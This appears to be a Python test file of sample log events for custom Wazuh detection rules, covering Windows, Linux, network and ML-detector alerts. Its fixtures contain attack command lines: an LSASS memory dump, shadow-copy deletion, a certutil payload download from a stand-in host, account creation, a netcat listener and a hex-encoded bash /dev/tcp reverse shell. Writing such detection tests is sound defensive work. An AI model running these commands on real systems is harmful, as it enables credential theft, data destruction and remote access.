"""Test cases for the custom Wazuh rules.

Each case is a log event in the shape Wazuh receives it from an agent, plus what should happen:
  expect     the rule ID that must match (or a list: any one of them)
  not_rule   a rule ID that must NOT be the final match (false-positive checks)
  sequence   a list of events sent in one session; `expect` must match on at least one of them
             (used for the frequency-based correlation rule)
  decoder    the decoder Wazuh must pick; if it picks another, the event is malformed and the case fails
"""
import json
from xml.sax.saxutils import escape

T0 = "2026-11-26T10:00:00.000Z"


def sysmon(event_id: int, **eventdata) -> dict:
    """A Sysmon event exactly as the Wazuh Windows agent ships it: the raw Windows event XML wrapped in
    JSON. The manager turns it into the win.system.* / win.eventdata.* fields the rules use, so the
    test covers that conversion too. Keyword names are camelCase; Sysmon's XML uses PascalCase."""
    data = {"utcTime": "2026-11-26 10:00:00.000", "user": "WIN-ENDPOINT\\labadmin", **eventdata}
    data_xml = "".join(f"<Data Name='{k[0].upper() + k[1:]}'>{escape(str(v))}</Data>" for k, v in data.items())
    xml = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
           "<Provider Name='Microsoft-Windows-Sysmon' Guid='{5770385f-c22a-43e0-bf4c-06f5698ffbd9}'/>"
           f"<EventID>{event_id}</EventID><Version>5</Version><Level>4</Level><Task>{event_id}</Task>"
           "<Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>"
           "<TimeCreated SystemTime='2026-11-26T10:00:00.0000000Z'/><EventRecordID>1000</EventRecordID>"
           "<Correlation/><Execution ProcessID='2200' ThreadID='3100'/>"
           "<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>win-endpoint</Computer>"
           f"<Security UserID='S-1-5-18'/></System><EventData>{data_xml}</EventData></Event>")
    return {
        "log_format": "eventchannel",
        "location": "EventChannel",
        "decoder": "windows_eventchannel",
        "event": json.dumps({"Message": f"Sysmon event {event_id}", "Event": xml}),
    }


def proc(image: str, command_line: str) -> dict:
    return sysmon(1, image=image, commandLine=command_line,
                  parentImage="C:\\Windows\\System32\\cmd.exe", parentCommandLine="cmd.exe",
                  processGuid="{11111111-1111-1111-1111-111111111111}", processId="4242",
                  integrityLevel="High", currentDirectory="C:\\Users\\labadmin\\")


def audit(syscall: int, comm: str, exe: str, key: str, extra: str) -> dict:
    """An auditd event as the Wazuh agent sends it (all records of one event joined on one line)."""
    msg = "msg=audit(1795600000.123:4001):"
    line = (f"type=SYSCALL {msg} arch=c000003e syscall={syscall} success=yes exit=3 a0=ffffff9c a1=55d0 "
            f"a2=441 a3=1b6 items=2 ppid=1500 pid=1600 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 "
            f"sgid=0 fsgid=0 tty=pts0 ses=3 comm=\"{comm}\" exe=\"{exe}\" key=\"{key}\" "
            f"type=CWD {msg} cwd=\"/home/labadmin\" {extra}")
    return {"log_format": "syslog", "location": "/var/log/audit/audit.log", "decoder": "auditd", "event": line}


def file_write(path: str, comm: str, exe: str) -> dict:
    parent = path.rsplit("/", 1)[0] + "/"
    msg = "msg=audit(1795600000.123:4001):"
    paths = (f"type=PATH {msg} item=0 name=\"{parent}\" inode=131073 dev=08:01 mode=040755 ouid=0 ogid=0 "
             f"rdev=00:00 nametype=PARENT "
             f"type=PATH {msg} item=1 name=\"{path}\" inode=131500 dev=08:01 mode=0100644 ouid=0 ogid=0 "
             f"rdev=00:00 nametype=NORMAL")
    return audit(257, comm, exe, "audit-wazuh-w", paths)


def execve(comm: str, exe: str, *args: str) -> dict:
    msg = "msg=audit(1795600000.123:4001):"
    argv = " ".join(f"a{i}={a}" for i, a in enumerate(args))
    extra = (f"type=EXECVE {msg} argc={len(args)} {argv} "
             f"type=PATH {msg} item=0 name=\"{exe}\" inode=2000 dev=08:01 mode=0100755 ouid=0 ogid=0 "
             f"rdev=00:00 nametype=NORMAL")
    return audit(59, comm, exe, "audit-wazuh-c", extra)


def json_event(location: str, obj: dict) -> dict:
    return {"log_format": "json", "location": location, "decoder": "json", "event": json.dumps(obj)}


def suricata_alert(signature: str, sid: int) -> dict:
    return json_event("/var/log/suricata/eve.json", {
        "timestamp": "2026-11-26T10:00:00.000000+0000", "flow_id": 1234567890, "in_iface": "eth0",
        "event_type": "alert", "src_ip": "10.10.1.30", "src_port": 51515, "dest_ip": "10.10.1.20",
        "dest_port": 22, "proto": "TCP", "community_id": "1:abc=",
        "alert": {"action": "allowed", "gid": 1, "signature_id": sid, "rev": 1, "signature": signature,
                  "category": "Attempted Information Leak", "severity": 2},
    })


def ml(verdict: str) -> dict:
    """An alert line as integrations/ml-detector/detector.py writes it (thesis syscall model)."""
    return json_event("/var/log/ml-detector/alerts.json", {"ml_detector": {
        "timestamp": "2026-11-26T10:00:00+00:00", "model": "thesis-rf-fixed", "parser": "fixed",
        "source": "watch", "verdict": verdict, "label": "malware" if verdict == "malicious" else "benign",
        "score": 0.86 if verdict == "malicious" else 0.12, "pid": 4242, "exe": "/tmp/.soclab-bot",
        "cmdline": "/tmp/.soclab-bot -c ...", "user": "labadmin", "syscalls": 1840, "distinct_syscalls": 23,
        "top_syscalls": "socket:150, connect:150, close:150, clone:150, wait4:12",
    }})


SYS32 = "C:\\Windows\\System32\\"
ENC = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABzAG8AYwAtAGwAYQBiAC0AZQBuAGMAbwBkAGUAZAAtAHQAZQBzAHQA"
REVSHELL_HEX = "62617368202D69203E26202F6465762F7463702F3132372E302E302E312F3434343420303E2631"

CASES = [
    # ------------------------------------------------------------------ Windows: should fire
    {"name": "LSASS opened by rundll32", "expect": "100101",
     **sysmon(10, sourceImage=SYS32 + "rundll32.exe", targetImage=SYS32 + "lsass.exe",
              grantedAccess="0x1fffff", sourceProcessId="4242", targetProcessId="640",
              callTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d204")},
    {"name": "comsvcs.dll MiniDump of LSASS", "expect": "100102",
     **proc(SYS32 + "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\AtomicRedTeam\\lsass.dmp full")},
    {"name": "PowerShell -EncodedCommand", "expect": "100103",
     **proc(SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", f"powershell.exe -NoProfile -EncodedCommand {ENC}")},
    {"name": "PowerShell -enc (abbreviated)", "expect": "100103",
     **proc(SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", f"powershell -w hidden -enc {ENC}")},
    {"name": "schtasks /create", "expect": "100104",
     **proc(SYS32 + "schtasks.exe", "schtasks.exe /create /tn SocLabTask /tr \"cmd.exe /c echo soc-lab\" /sc onlogon /ru System /f")},
    {"name": "Registry Run key set", "expect": ["100105", "100111"],
     **sysmon(13, eventType="SetValue", image=SYS32 + "reg.exe",
              targetObject="HKU\\S-1-5-21-1111-2222-3333-500\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SocLab",
              details="C:\\Windows\\System32\\calc.exe")},
    {"name": "Discovery burst (5+ recon commands)", "expect": "100107", "sequence": [
        proc(SYS32 + "whoami.exe", "whoami /all"),
        proc(SYS32 + "net.exe", "net user"),
        proc(SYS32 + "net.exe", "net localgroup administrators"),
        proc(SYS32 + "systeminfo.exe", "systeminfo"),
        proc(SYS32 + "ipconfig.exe", "ipconfig /all"),
        proc(SYS32 + "tasklist.exe", "tasklist"),
        proc(SYS32 + "HOSTNAME.EXE", "hostname"),
    ]},
    {"name": "vssadmin delete shadows", "expect": "100108",
     **proc(SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")},
    {"name": "certutil -urlcache download", "expect": "100109",
     **proc(SYS32 + "certutil.exe", "certutil.exe -urlcache -split -f https://example.com/payload.txt C:\\Users\\Public\\p.txt")},
    {"name": "net user /add", "expect": "100110",
     **proc(SYS32 + "net.exe", "net.exe user soclab-atk S0cLab!Temp#2026 /add")},

    # ------------------------------------------------------------------ Windows: should NOT fire
    {"name": "Defender reading LSASS (benign)", "not_rule": "100101",
     **sysmon(10, sourceImage="C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe",
              targetImage=SYS32 + "lsass.exe", grantedAccess="0x1010", sourceProcessId="3000", targetProcessId="640")},
    {"name": "Plain PowerShell command (benign)", "not_rule": "100103",
     **proc(SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -Command Get-Date")},
    {"name": "schtasks /query (benign)", "not_rule": "100104",
     **proc(SYS32 + "schtasks.exe", "schtasks.exe /query /fo LIST")},
    {"name": "certutil -hashfile (benign)", "not_rule": "100109",
     **proc(SYS32 + "certutil.exe", "certutil.exe -hashfile C:\\Windows\\notepad.exe SHA256")},
    {"name": "net user lookup (benign)", "not_rule": "100110",
     **proc(SYS32 + "net.exe", "net.exe user labadmin")},

    # ------------------------------------------------------------------ Linux: should fire
    {"name": "/etc/passwd written by useradd", "expect": "100120",
     **file_write("/etc/passwd", "useradd", "/usr/sbin/useradd")},
    {"name": "sudoers drop-in written", "expect": "100121",
     **file_write("/etc/sudoers.d/soclab", "tee", "/usr/bin/tee")},
    {"name": "/etc/crontab modified", "expect": "100122",
     **file_write("/etc/crontab", "tee", "/usr/bin/tee")},
    {"name": "root authorized_keys modified", "expect": "100123",
     **file_write("/root/.ssh/authorized_keys", "tee", "/usr/bin/tee")},
    {"name": "netcat listener", "expect": "100124",
     **execve("nc", "/usr/bin/nc.openbsd", "\"nc\"", "\"-lvnp\"", "\"4444\"")},
    {"name": "bash /dev/tcp reverse shell (hex-encoded arg)", "expect": "100125",
     **execve("bash", "/usr/bin/bash", "\"bash\"", "\"-c\"", REVSHELL_HEX)},

    # ------------------------------------------------------------------ Linux: should NOT fire
    {"name": "ls run by admin (benign)", "not_rule": "100124",
     **execve("ls", "/usr/bin/ls", "\"ls\"", "\"-la\"")},

    # ------------------------------------------------------------------ Network
    {"name": "Lab SYN-threshold port scan", "expect": "100130",
     **suricata_alert("SOC-LAB port scan - many SYNs from one source", 9000001)},
    {"name": "ET SCAN signature", "expect": "100130",
     **suricata_alert("ET SCAN Possible Nmap User-Agent Observed", 2024364)},
    {"name": "Non-scan Suricata alert (benign for 100130)", "not_rule": "100130",
     **suricata_alert("ET POLICY curl User-Agent Outbound", 2013028)},

    # ------------------------------------------------------------------ ML detector + Claude summaries
    {"name": "ML detector: malicious flow", "expect": "100140", **ml("malicious")},
    {"name": "ML detector: benign flow", "not_rule": "100140", **ml("benign")},
    {"name": "Claude summary record", "expect": "100150",
     **json_event("/var/ossec/logs/claude-summaries.json", {"claude_summary": {
         "alert_id": "1795600000.4001", "rule_id": "100101", "agent": "win-endpoint",
         "headline": "rundll32 opened LSASS: likely credential dumping", "what_happened": "...",
         "likely_malicious": "likely", "severity": "high", "next_steps": ["Isolate the host"]}})},
]
